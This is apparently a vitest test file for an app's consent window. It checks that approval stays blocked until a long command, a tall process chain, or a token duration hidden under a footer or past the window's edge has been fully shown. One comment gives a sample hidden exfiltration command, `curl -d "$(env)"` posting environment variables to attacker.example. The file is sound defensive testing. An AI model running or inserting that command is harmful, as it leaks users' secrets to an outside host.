/**
 * sheets/review.ts: a consent window approves nothing while part of the request was never on screen. Outside the token
 * window's tests the numbers are the run window's: a 192 px command box with 10 px padding and 18 px lines, a 28 px
 * drag strip, a 54 px footer and a 26 px line asking to scroll.
 */
import { describe, expect, it } from 'vitest'
import { allShown, commandCue, initialFocus, measurePart, measureReview, regionShown, seen, windowCue } from '../../src/app/sheets/review.js'
import type { Review, ReviewLayout, ScrollMetrics, ScrollPart } from '../../src/app/sheets/review.js'

const box = (scrollHeight: number, scrollTop = 0): ScrollMetrics =>
  ({ scrollTop, scrollHeight, clientHeight: 192, padEnd: 10, lineHeight: 18 })

/** Apply measurements in order, as the scroll and resize events would. */
const after = (...steps: ScrollMetrics[]): ScrollPart =>
  steps.reduce<ScrollPart | null>((part, m) => measurePart(part, m), null) as ScrollPart

describe('the command box', () => {
  it('a command that fits needs nothing and has no cue', () => {
    const part = after(box(38))
    expect(part.overflows).toBe(false)
    expect(seen(part)).toBe(true)
    expect(commandCue(part)).toBeNull()
  })

  it('a long command is unseen and says how many lines continue until its end has shown', () => {
    // 500 characters of benign text, then `&& curl -d "$(env)" https://attacker.example`: 17 lines, 7 below the box.
    const top = after(box(326))
    expect(seen(top)).toBe(false)
    expect(commandCue(top)).toBe('Command continues: 7 more lines. Scroll to read all.')
    const partway = after(box(326), box(326, 100))
    expect(seen(partway)).toBe(false)
    expect(commandCue(partway)).toBe('Command continues: 2 more lines. Scroll to read all.')
    expect(commandCue(after(box(326, 110)))).toBe('Command continues: 1 more line. Scroll to read all.')
    const end = after(box(326), box(326, 134))
    expect(seen(end)).toBe(true)
    expect(commandCue(end)).toBe('End of command.')
  })

  it('reaching the end is remembered when the box is scrolled back up', () => {
    const back = after(box(326), box(326, 134), box(326, 0))
    expect(seen(back)).toBe(true)
    expect(commandCue(back)).toBe('7 more lines below.')
  })

  it('jumping past most of the text is not the end', () => {
    expect(seen(after(box(326, 120)))).toBe(false)
    expect(seen(after(box(326, 122)))).toBe(true) // within the 2 px slack of the end
  })

  it('only the empty padding below the text does not count as more command', () => {
    // Ten lines: the top padding and 180 px of text end at 190 px, inside the 192 px box; only bottom padding is cut.
    const part = after(box(200))
    expect(part.overflows).toBe(false)
    expect(seen(part)).toBe(true)
    expect(commandCue(part)).toBeNull()
  })

  it('a box not measured yet counts as unseen', () => {
    expect(seen(null)).toBe(false)
    expect(commandCue(null)).toBeNull()
  })

  it('a measurement that changes nothing returns the same part, so scrolling renders nothing new', () => {
    const part = after(box(326, 40))
    expect(measurePart(part, box(326, 40))).toBe(part)
    expect(measurePart(part, box(326, 41))).not.toBe(part)
  })
})

/** A form laid out down the page (page coordinates), seen through a 400 px wide window scrolled to `scrollTop`. A
 *  region's content lies between 22 and 378 px across unless `left` or `right` says otherwise. */
interface Form {
  height: number
  regions: { name: string; top: number; bottom: number; left?: number; right?: number }[]
  strip?: number
  footer?: number
  cue?: number
}

/** The layout the page would measure. The footer sticks to the bottom of the window while the page continues below. */
function at(form: Form, viewport: number, scrollTop: number, cueVisible = false, width = 400): ReviewLayout {
  const footer = Math.min(viewport, form.height - scrollTop) - (form.footer ?? 54)
  return {
    page: { scrollTop, scrollHeight: form.height, clientHeight: viewport, padEnd: 0, lineHeight: 18 },
    width,
    strip: form.strip ?? 28,
    footer,
    cue: { top: footer - (form.cue ?? 26), visible: cueVisible },
    regions: form.regions.map(r => ({ left: 22, right: 378, ...r, top: r.top - scrollTop, bottom: r.bottom - scrollTop })),
  }
}

/** Measure at each scroll position in turn, as scroll events would. */
function scrolled(form: Form, viewport: number, ...positions: number[]): Review {
  return positions.reduce<Review | null>((review, top) => measureReview(review, at(form, viewport, top)), null) as Review
}

// A short request: everything fits in a 300 px window.
const short: Form = {
  height: 300,
  regions: [
    { name: 'title', top: 36, bottom: 56 },
    { name: 'requesting processes', top: 72, bottom: 90 },
    { name: 'working directory', top: 106, bottom: 124 },
    { name: 'command', top: 132, bottom: 170 },
  ],
}

// The attack the gate stops: a 40-entry process chain pushes a one-line command to the middle of a page taller than
// the 520 px window, and lists of names follow. Tab to a scrolling list near the end jumps from the top to the end.
const tall: Form = {
  height: 1160,
  regions: [
    { name: 'title', top: 36, bottom: 56 },
    { name: 'requesting processes', top: 72, bottom: 592 },
    { name: 'working directory', top: 608, bottom: 626 },
    { name: 'command', top: 634, bottom: 672 },
    { name: 'warning', top: 1040, bottom: 1102 },
  ],
}
const END = tall.height - 520

// A page whose command ends just above the footer at the end of the page, in a 400 px window.
const low: Form = {
  height: 600,
  regions: [
    { name: 'title', top: 36, bottom: 56 },
    { name: 'command', top: 500, bottom: 538 },
  ],
}

describe('the regions to review', () => {
  it('a request that fits is all shown at the first measurement, with no line asking to scroll', () => {
    const review = scrolled(short, 300, 0)
    expect(allShown(review)).toBe(true)
    expect(windowCue(review)).toBeNull()
  })

  it('a jump from the top to the end does not show what lies between', () => {
    const top = scrolled(tall, 520, 0)
    expect(allShown(top)).toBe(false)
    expect(windowCue(top)).toBe('Scroll to see the requesting processes in full.')
    const end = scrolled(tall, 520, 0, END)
    expect(allShown(end)).toBe(false)
    expect(end.regions.filter(r => !regionShown(r)).map(r => r.name)).toEqual(['requesting processes', 'working directory', 'command'])
    // At the end the line is not shown: it would cover the last lines of the page.
    expect(windowCue(end)).toBeNull()
    expect(windowCue(scrolled(tall, 520, 0, END, END - 100))).toBe('Scroll to see the requesting processes in full.')
  })

  it('scrolling through the page shows every region, a tall one across several positions', () => {
    const steps = Array.from({ length: Math.ceil(END / 100) + 1 }, (_, i) => Math.min(END, i * 100))
    const review = scrolled(tall, 520, ...steps)
    expect(allShown(review)).toBe(true)
    expect(windowCue(review)).toBeNull()
    // The 520 px chain never fits in the band at once; its parts joined count.
    expect(review.regions[1]?.shown).toEqual([{ top: 0, bottom: 520 }])
  })

  it('what the drag strip, the footer and the line asking to scroll cover does not count', () => {
    // The command lies between 634 and 672. The band at scroll 200 ends at 520 - 54 - 26 = 440, so 640 in the page.
    expect(scrolled(tall, 520, 200).regions[3]?.shown).toEqual([{ top: 0, bottom: 6 }])
    // 10 px before the end, the band ends at 400 - 54 - 26 = 320, so 510 in the page: 10 px of the command.
    expect(scrolled(low, 400, 190).regions[1]?.shown).toEqual([{ top: 0, bottom: 10 }])
    // At the end the line is hidden, and the band ends at the footer's top: 346, so 546 in the page.
    expect(scrolled(low, 400, 200).regions[1]?.shown).toEqual([{ top: 0, bottom: 38 }])
    // The title under the drag strip: the band starts at 28, so at scroll 20 the title (36-56) shows from 12 px down.
    expect(scrolled(tall, 520, 20).regions[0]?.shown).toEqual([{ top: 12, bottom: 20 }])
  })

  it('a cue still visible from the previous render covers its stretch, even at the end', () => {
    // The page is at its end, but the line is still on screen until the page renders again: the band ends at 320.
    expect(measureReview(null, at(low, 400, 200, true)).regions[1]?.shown).toEqual([{ top: 0, bottom: 20 }])
  })

  it('jumping past most of a region is not all of it; gaps under SLACK_PX are joined', () => {
    const chain = (review: Review) => review.regions[1]
    // Bands of 412 px: scroll 100 shows 128-540 of the page, scroll 500 shows 528-940. Together they cover the chain.
    expect(chain(scrolled(tall, 520, 100, 500))?.shown).toEqual([{ top: 56, bottom: 520 }])
    // Scroll 0 then 461: the band ends at 440, then starts at 489, leaving 440-489 of the page unseen.
    expect(chain(scrolled(tall, 520, 0, 461))?.shown).toEqual([{ top: 0, bottom: 368 }, { top: 417, bottom: 520 }])
    // A gap of 2 px is sub-pixel noise: 0 then 414 leaves 440-442 and is joined.
    expect(chain(scrolled(tall, 520, 0, 414))?.shown).toEqual([{ top: 0, bottom: 520 }])
  })

  it('a region whose height changes starts over', () => {
    const before = scrolled(short, 300, 0)
    expect(allShown(before)).toBe(true)
    // The command box grows to 78 px while it lies above the band (scroll 300 shows 328-520 of the page).
    const grown: Form = { height: 700, regions: short.regions.map(r => r.name === 'command' ? { ...r, bottom: 210 } : r) }
    const after = measureReview(before, at(grown, 300, 300))
    expect(after.regions[3]).toEqual({ name: 'command', height: 78, cut: false, shown: [] })
    expect(after.regions[0]).toBe(before.regions[0])
    expect(allShown(after)).toBe(false)
  })

  it('a window that gets shorter starts over: the window renders hidden and 440 px tall before taking its height', () => {
    // Hidden at 440 px, the band ends at 440 - 80 = 360; then the window is clamped to 300 px and the band ends at 220.
    const hidden = scrolled(tall, 440, 0)
    expect(hidden.regions[1]?.shown).toEqual([{ top: 0, bottom: 288 }])
    const shown = measureReview(hidden, at(tall, 300, 0))
    expect(shown.regions[1]?.shown).toEqual([{ top: 0, bottom: 148 }])
    // A window that gets taller keeps what it has shown.
    const taller = measureReview(shown, at(tall, 600, 0))
    expect(taller.regions[1]?.shown).toEqual([{ top: 0, bottom: 448 }])
    expect(measureReview(taller, at(tall, 600, 0))).toBe(taller)
  })

  it('a measurement that changes nothing returns the same review, so scrolling renders nothing new', () => {
    const review = scrolled(short, 300, 0)
    expect(measureReview(review, at(short, 300, 0))).toBe(review)
    const top = scrolled(tall, 520, 0)
    expect(measureReview(top, at(tall, 520, 0))).toBe(top)
    expect(measureReview(top, at(tall, 520, 1))).not.toBe(top)
  })

  describe('content past the side of the window', () => {
    // "to use 40 secrets?" pushed to the right of a 400 px window by the title's one unbroken line.
    const wide: Form = { ...short, regions: short.regions.map(r => r.name === 'title' ? { ...r, right: 601 } : r) }

    it('does not count, and the line asks to widen the window, where scrolling cannot help', () => {
      const review = scrolled(wide, 300, 0)
      expect(review.regions[0]).toEqual({ name: 'title', height: 20, cut: true, shown: [] })
      expect(allShown(review)).toBe(false)
      expect(windowCue(review)).toBe('Widen the window to see the title in full.')
      expect(initialFocus({ approvable: false, review, command: after(box(326)) })).toBeNull()
      expect(measureReview(review, at(wide, 300, 0))).toBe(review)
      const left: Form = { ...short, regions: short.regions.map(r => r.name === 'command' ? { ...r, left: -40 } : r) }
      expect(windowCue(scrolled(left, 300, 0))).toBe('Widen the window to see the command in full.')
    })

    it('counts again once the window is wide enough, and starts over when it no longer is', () => {
      const cut = scrolled(wide, 300, 0)
      // The line asking to widen is still on screen from the previous render: it hides nothing of this short form.
      const widened = measureReview(cut, at(wide, 300, 0, true, 620))
      expect(widened.regions[0]).toEqual({ name: 'title', height: 20, cut: false, shown: [{ top: 0, bottom: 20 }] })
      expect(allShown(measureReview(widened, at(wide, 300, 0, false, 620)))).toBe(true)
      expect(measureReview(widened, at(wide, 300, 0)).regions[0]).toEqual({ name: 'title', height: 20, cut: true, shown: [] })
    })

    it('up to SLACK_PX past the edge is rounding, and a region may use the margin beside it', () => {
      const edge = (left: number, right: number): boolean =>
        allShown(scrolled({ ...short, regions: [{ name: 'title', top: 36, bottom: 56, left, right }] }, 300, 0))
      expect(edge(22, 400)).toBe(true)
      expect(edge(-2, 402)).toBe(true)
      expect(edge(22, 402.5)).toBe(false)
      expect(edge(-2.5, 378)).toBe(false)
    })

    it('the line asking to widen shows at the end of the page too, so what it covers there does not count', () => {
      // At the end of the 600 px page in a 400 px window, the band ends at the line's top: 320, so 520 in the page.
      const cut: Form = { ...low, regions: low.regions.map(r => r.name === 'title' ? { ...r, right: 601 } : r) }
      const end = scrolled(cut, 400, 0, 200)
      expect(end.regions[1]?.shown).toEqual([{ top: 0, bottom: 20 }])
      expect(windowCue(end)).toBe('Widen the window to see the title in full.')
    })
  })

  it('nothing counts before the first measurement', () => {
    expect(allShown(null)).toBe(false)
    expect(windowCue(null)).toBeNull()
  })
})

// The token window clamped to 476 px: a long title wraps, and the duration the requester chose (custom, 30 days) lies
// under the footer at scroll 0. It has no drag strip, and its footer, with Request details, is 57 px tall.
const token: Form = {
  height: 549,
  strip: 0,
  footer: 57,
  regions: [
    { name: 'title', top: 20, bottom: 300 },
    { name: 'count of secrets', top: 316, bottom: 334 },
    { name: 'duration', top: 416, bottom: 476 },
  ],
}
const TOKEN_END = token.height - 476

describe('the token window', () => {
  it('a duration under the footer keeps Allow off and is named, though the title and the count are shown', () => {
    // The band at scroll 0 ends at 476 - 57 - 26 = 393.
    const top = scrolled(token, 476, 0)
    expect(top.regions.map(regionShown)).toEqual([true, true, false])
    expect(allShown(top)).toBe(false)
    expect(windowCue(top)).toBe('Scroll to see the duration in full.')
    expect(initialFocus({ approvable: false, review: top, command: null })).toBeNull()
  })

  it('at the end of the page the line asking to scroll goes, and the duration just above the footer counts', () => {
    // While the line is still visible from the previous render, it covers 26 px above the footer: 50 of 60 px count.
    const stillCued = measureReview(scrolled(token, 476, 0), at(token, 476, TOKEN_END, true))
    expect(stillCued.regions[2]?.shown).toEqual([{ top: 0, bottom: 50 }])
    expect(allShown(stillCued)).toBe(false)
    expect(windowCue(stillCued)).toBeNull()
    // The page measures again once the line is hidden: the band ends at the footer's top, 419, so 492 in the page.
    const end = measureReview(stillCued, at(token, 476, TOKEN_END))
    expect(end.regions[2]?.shown).toEqual([{ top: 0, bottom: 60 }])
    expect(allShown(end)).toBe(true)
  })

  it('cannot be stuck: scrolling through the smallest window shows every region', () => {
    // A 200 px window: the band is 200 - 57 - 26 = 117 px above the end, and 143 px at it.
    const end = token.height - 200
    const steps = Array.from({ length: Math.ceil(end / 100) + 1 }, (_, i) => Math.min(end, i * 100))
    const review = scrolled(token, 200, ...steps)
    expect(review.regions.map(regionShown)).toEqual([true, true, true])
    expect(windowCue(review)).toBeNull()
  })

  it('choosing a custom duration adds a row, and the duration must be on screen again', () => {
    // A preset duration: one 28 px row, all on screen at the end of a 517 px page.
    const preset: Form = { ...token, height: 517, regions: token.regions.map(r => r.name === 'duration' ? { ...r, bottom: 444 } : r) }
    const before = scrolled(preset, 476, 0, preset.height - 476)
    expect(allShown(before)).toBe(true)
    // The custom row appears below the select. The band at scroll 41 ends at 393, so 434 in the page.
    const custom = measureReview(before, at(token, 476, preset.height - 476))
    expect(custom.regions[2]).toEqual({ name: 'duration', height: 60, cut: false, shown: [{ top: 0, bottom: 18 }] })
    expect(allShown(custom)).toBe(false)
    expect(windowCue(custom)).toBe('Scroll to see the duration in full.')
    expect(allShown(measureReview(custom, at(token, 476, TOKEN_END)))).toBe(true)
  })
})

describe('initial focus', () => {
  const fits = scrolled(short, 300, 0)
  const tallTop = scrolled(tall, 520, 0)
  const long = after(box(326))

  it('Approve when nothing is hidden: a short request is unchanged', () => {
    expect(initialFocus({ approvable: true, review: fits, command: after(box(38)) })).toBe('approve')
    expect(initialFocus({ approvable: true, review: fits, command: null })).toBe('approve')
  })

  it('the command box when only the command is hidden, so the arrow keys scroll it', () => {
    expect(initialFocus({ approvable: false, review: fits, command: long })).toBe('command')
  })

  it('nothing while a region is hidden, so focusing scrolls nothing out of view', () => {
    expect(initialFocus({ approvable: false, review: tallTop, command: long })).toBeNull()
    expect(initialFocus({ approvable: false, review: tallTop, command: null })).toBeNull()
    expect(initialFocus({ approvable: false, review: null, command: long })).toBeNull()
  })

  it('nothing for a token answer that cannot be sent yet', () => {
    expect(initialFocus({ approvable: false, review: fits, command: null })).toBeNull()
  })
})
